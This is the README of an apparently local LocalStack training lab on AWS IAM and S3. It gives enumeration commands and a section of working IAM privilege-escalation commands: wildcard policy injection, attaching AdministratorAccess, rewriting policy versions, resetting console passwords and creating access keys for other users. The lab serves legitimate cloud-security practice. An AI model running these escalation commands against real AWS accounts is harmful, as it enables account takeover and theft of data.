# Lab 04 — S3 and IAM Arena

**Theme:** FinTrust Cloud Environment · **Services:** IAM, S3, STS
**Type:** Practice arena — no attack narrative, just resources and commands

---

## Quick Start

```bash
chmod +x start.sh destroy.sh
./start.sh
```

`start.sh` prints access keys for `alice`, `charlie`, and `privesc-player`. All commands below use `awslocal` which automatically targets `http://localhost:4566`.

```bash
./destroy.sh   # tear down when done
```

---

## Environment Map

### IAM Users

| User | Groups | Inline Policy | Attached Policy | SSH Key | Login Profile | Access Key |
|------|--------|--------------|-----------------|---------|---------------|------------|
| `alice` | developers | `alice-s3-write` | `FinTrustS3ReadPolicy` | ✓ | ✓ | ✓ |
| `bob` | developers, ops | — | `FinTrustEC2ReadPolicy` | ✓ | — | — |
| `charlie` | — | `charlie-ec2-describe` | — | — | — | ✓ |
| `dave` | admins | — | — (via group) | — | ✓ | — |
| `privesc-player` | — | all PrivEsc perms | — | — | — | ✓ |

### IAM Groups

| Group | Inline Policy | Attached Policy | Members |
|-------|--------------|-----------------|---------|
| `developers` | `developers-inline-policy` | `FinTrustS3ReadPolicy` | alice, bob |
| `ops` | `ops-inline-policy` | `FinTrustEC2ReadPolicy` | bob |
| `admins` | — | `AdministratorAccess` | dave |

### IAM Roles

| Role | Trusted By | Inline Policy | Attached Policy |
|------|-----------|--------------|-----------------|
| `WebAppServiceRole` | lambda, ec2 | `webapp-s3-policy` | `AmazonDynamoDBReadOnlyAccess` |
| `DataPipelineRole` | lambda | `pipeline-s3-policy` | — |
| `AuditReadRole` | account root | — | `ReadOnlyAccess` |

### Custom Managed Policies

| Policy | ARN suffix |
|--------|-----------|
| `FinTrustS3ReadPolicy` | `policy/FinTrustS3ReadPolicy` |
| `FinTrustEC2ReadPolicy` | `policy/FinTrustEC2ReadPolicy` |

### S3 Buckets

| Bucket | ACL | Versioning | Public Access Block | Objects |
|--------|-----|-----------|---------------------|---------|
| `arena-public-docs` | public-read | Enabled | Off | readme.txt, reports/q1-summary.txt, reports/q2-summary.txt, reports/annual-report.txt (2 versions) |
| `arena-internal-config` | private | Disabled | On (all) | config.json, secrets/db-credentials.txt |
| `arena-archive` | private | Disabled | On (all) | archive/2024/annual-report.txt, archive/2025/h1-report.txt |

---

## IAM Commands

### General

```bash
# List all users
awslocal iam list-users

# List all groups in the account
awslocal iam list-groups
```

### Users

```bash
# List groups a user belongs to
awslocal iam list-groups-for-user --user-name alice
awslocal iam list-groups-for-user --user-name bob     # two groups

# List inline policies on a user
awslocal iam list-user-policies --user-name alice
awslocal iam list-user-policies --user-name charlie

# Read an inline policy document
awslocal iam get-user-policy --user-name alice --policy-name alice-s3-write
awslocal iam get-user-policy --user-name charlie --policy-name charlie-ec2-describe

# List managed policies attached to a user
awslocal iam list-attached-user-policies --user-name alice
awslocal iam list-attached-user-policies --user-name bob

# List access keys for a user
awslocal iam list-access-keys --user-name alice
awslocal iam list-access-keys --user-name charlie

# SSH public keys
awslocal iam list-ssh-public-keys --user-name alice
awslocal iam list-ssh-public-keys --user-name bob

# Read SSH key detail (get the key ID from list-ssh-public-keys first)
awslocal iam get-ssh-public-key \
  --user-name alice \
  --ssh-public-key-id <SSH_KEY_ID> \
  --encoding SSH

# Check if a user can log in to the web console
awslocal iam get-login-profile --user-name alice   # exists  → console access enabled
awslocal iam get-login-profile --user-name dave    # exists  → console access enabled
awslocal iam get-login-profile --user-name bob     # NoSuchEntity → no console access
awslocal iam get-login-profile --user-name charlie # NoSuchEntity → no console access
```

### Groups

```bash
# List inline policies on a group
awslocal iam list-group-policies --group-name developers
awslocal iam list-group-policies --group-name ops

# Read a group inline policy document
awslocal iam get-group-policy --group-name developers --policy-name developers-inline-policy
awslocal iam get-group-policy --group-name ops --policy-name ops-inline-policy

# List managed policies attached to a group
awslocal iam list-attached-group-policies --group-name developers
awslocal iam list-attached-group-policies --group-name admins

# List members of a group
awslocal iam get-group --group-name developers
awslocal iam get-group --group-name admins
```

### Managed Policies

```bash
# Get policy metadata (includes default version ID)
POLICY_ARN=$(awslocal iam list-policies --scope Local \
  --query "Policies[?PolicyName=='FinTrustS3ReadPolicy'].Arn" --output text)
awslocal iam get-policy --policy-arn "$POLICY_ARN"

# Read the policy document for a specific version
awslocal iam get-policy-version --policy-arn "$POLICY_ARN" --version-id v1

# List all local (customer-managed) policies
awslocal iam list-policies --scope Local
```

### Roles

```bash
# List all roles
awslocal iam list-roles

# Get role details (includes trust policy)
awslocal iam get-role --role-name WebAppServiceRole
awslocal iam get-role --role-name DataPipelineRole
awslocal iam get-role --role-name AuditReadRole

# List managed policies attached to a role
awslocal iam list-attached-role-policies --role-name WebAppServiceRole
awslocal iam list-attached-role-policies --role-name AuditReadRole

# List inline policies on a role
awslocal iam list-role-policies --role-name WebAppServiceRole
awslocal iam list-role-policies --role-name DataPipelineRole

# Read a role inline policy document
awslocal iam get-role-policy --role-name WebAppServiceRole --policy-name webapp-s3-policy
awslocal iam get-role-policy --role-name DataPipelineRole --policy-name pipeline-s3-policy
```

---

## IAM PrivEsc Commands

These are practiced using `privesc-player` credentials. Set them first:

```bash
export AWS_ACCESS_KEY_ID=<privesc_player_access_key_id>
export AWS_SECRET_ACCESS_KEY=<privesc_player_secret_access_key>
```

### PutUserPolicy — inject an inline policy into any user

```bash
awslocal iam put-user-policy \
  --user-name charlie \
  --policy-name charlie-escalated \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}'
```

### PutGroupPolicy — inject an inline policy into any group

```bash
awslocal iam put-group-policy \
  --group-name ops \
  --policy-name ops-escalated \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}'
```

### PutRolePolicy — inject an inline policy into any role

```bash
awslocal iam put-role-policy \
  --role-name DataPipelineRole \
  --policy-name escalated-policy \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}'
```

### AttachUserPolicy — attach a managed policy to any user

```bash
awslocal iam attach-user-policy \
  --user-name charlie \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
```

### AttachGroupPolicy — attach a managed policy to any group

```bash
awslocal iam attach-group-policy \
  --group-name ops \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
```

### AttachRolePolicy — attach a managed policy to any role

```bash
awslocal iam attach-role-policy \
  --role-name DataPipelineRole \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
```

### CreatePolicyVersion — push a new (admin) version of an existing policy

```bash
POLICY_ARN=$(awslocal iam list-policies --scope Local \
  --query "Policies[?PolicyName=='FinTrustS3ReadPolicy'].Arn" --output text)

awslocal iam create-policy-version \
  --policy-arn "$POLICY_ARN" \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' \
  --set-as-default
```

### AddUserToGroup — add any user to any group

```bash
awslocal iam add-user-to-group --user-name charlie --group-name admins
```

### CreateLoginProfile — grant web console access to a user

```bash
awslocal iam create-login-profile \
  --user-name charlie \
  --password "NewP@ss2026!" \
  --no-password-reset-required
```

### UpdateLoginProfile — change an existing console password

```bash
awslocal iam update-login-profile \
  --user-name alice \
  --password "Pwned@2026!"
```

### CreateAccessKey — generate new programmatic credentials for any user

```bash
awslocal iam create-access-key --user-name dave
```

---

## S3 Commands

### Buckets

```bash
# List all buckets
awslocal s3api list-buckets
awslocal s3api list-buckets --query "Buckets[].Name"
awslocal s3 ls

# Check bucket region
awslocal s3api get-bucket-location --bucket arena-public-docs
awslocal s3api get-bucket-location --bucket arena-internal-config

# Check public access block settings
awslocal s3api get-public-access-block --bucket arena-public-docs   # all false
awslocal s3api get-public-access-block --bucket arena-internal-config  # all true

# Check bucket ACL
awslocal s3api get-bucket-acl --bucket arena-public-docs

# Check bucket policy
awslocal s3api get-bucket-policy --bucket arena-public-docs
awslocal s3api get-bucket-policy --bucket arena-internal-config

# Check whether bucket policy makes it public
awslocal s3api get-bucket-policy-status --bucket arena-public-docs
awslocal s3api get-bucket-policy-status --bucket arena-internal-config

# List objects (all three methods)
awslocal s3api list-objects-v2 --bucket arena-public-docs
awslocal s3api list-objects   --bucket arena-public-docs
awslocal s3 ls arena-public-docs
awslocal s3 ls arena-public-docs --recursive

# Check object versions (versioned bucket)
awslocal s3api list-object-versions --bucket arena-public-docs
awslocal s3api list-object-versions --bucket arena-public-docs \
  --prefix reports/annual-report.txt

# Check object ACL
awslocal s3api get-object-acl --bucket arena-public-docs --key readme.txt
awslocal s3api get-object-acl --bucket arena-public-docs --key reports/q2-summary.txt

# Download objects
awslocal s3 cp s3://arena-public-docs/readme.txt /tmp/readme.txt
awslocal s3 cp s3://arena-public-docs/reports/q1-summary.txt -

# Download a specific object version
VERSION_ID=$(awslocal s3api list-object-versions \
  --bucket arena-public-docs \
  --prefix reports/annual-report.txt \
  --query 'Versions[0].VersionId' --output text)

awslocal s3api get-object \
  --bucket arena-public-docs \
  --key reports/annual-report.txt \
  --version-id "$VERSION_ID" \
  /tmp/annual-report-v1.txt

# Anonymous / unauthenticated listing (path-style, LocalStack)
curl -s http://localhost:4566/arena-public-docs | python3 -c "
import sys
try:
    import xml.dom.minidom
    print(xml.dom.minidom.parseString(sys.stdin.read()).toprettyxml())
except:
    print(sys.stdin.read())
"
```

---

## Reset PrivEsc Changes

After practising PrivEsc, reset the environment without a full destroy:

```bash
# Remove injected policies
awslocal iam delete-user-policy --user-name charlie --policy-name charlie-escalated 2>/dev/null || true
awslocal iam delete-group-policy --group-name ops --policy-name ops-escalated 2>/dev/null || true
awslocal iam delete-role-policy --role-name DataPipelineRole --policy-name escalated-policy 2>/dev/null || true

# Detach escalated managed policies
awslocal iam detach-user-policy --user-name charlie \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess 2>/dev/null || true
awslocal iam detach-group-policy --group-name ops \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess 2>/dev/null || true
awslocal iam detach-role-policy --role-name DataPipelineRole \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess 2>/dev/null || true

# Remove charlie from admins
awslocal iam remove-user-from-group --user-name charlie --group-name admins 2>/dev/null || true

# Delete charlie's login profile
awslocal iam delete-login-profile --user-name charlie 2>/dev/null || true

# Delete dave's extra access key (list keys first to find the new one)
awslocal iam list-access-keys --user-name dave
# awslocal iam delete-access-key --user-name dave --access-key-id <new-key-id>
```
